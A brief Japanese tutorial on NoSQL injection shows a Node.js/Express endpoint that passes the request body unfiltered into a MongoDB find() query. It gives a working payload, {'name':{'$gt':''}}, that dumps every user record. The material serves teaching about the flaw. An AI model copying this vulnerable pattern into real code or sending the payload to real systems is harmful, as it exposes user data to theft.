# NoSQLインジェクション



## 脆弱なソースコード(Node.js)
```
const express = require('express')
const app = express()
app.use(express.json())

const MongoClient = require('mongodb').MongoClient;
MongoClient.connect('mongodb://localhost:27017/test_db', { minPoolSize: 20, maxPoolSize: 20 },async (error, client) => {
  if (error) {
    console.log('error :', error);
  } else {
    app.locals.db = client.db('test_db');
    app.post('/', async (req, res) => {
      const result = await res.app.locals.db
        .collection('users')
        .find(req.body)
        .toArray();
        res.json(result);
    })
    // start express server
    var server = app.listen(3003, function(){
      console.log("listening to PORT:" + server.address().port);
    });
  }
})
```

## 攻撃方法

正常系

```
POST / HTTP/1.1
Host: localhost:3003
Content-Type: application/json
Content-Length: 15

{"name":"Jane"}
```

に対して

```
POST / HTTP/1.1
Host: localhost:3003
Content-Type: application/json
Content-Length: 19

{"name":{"$gt":""}}
```
で全員分のデータが取得できる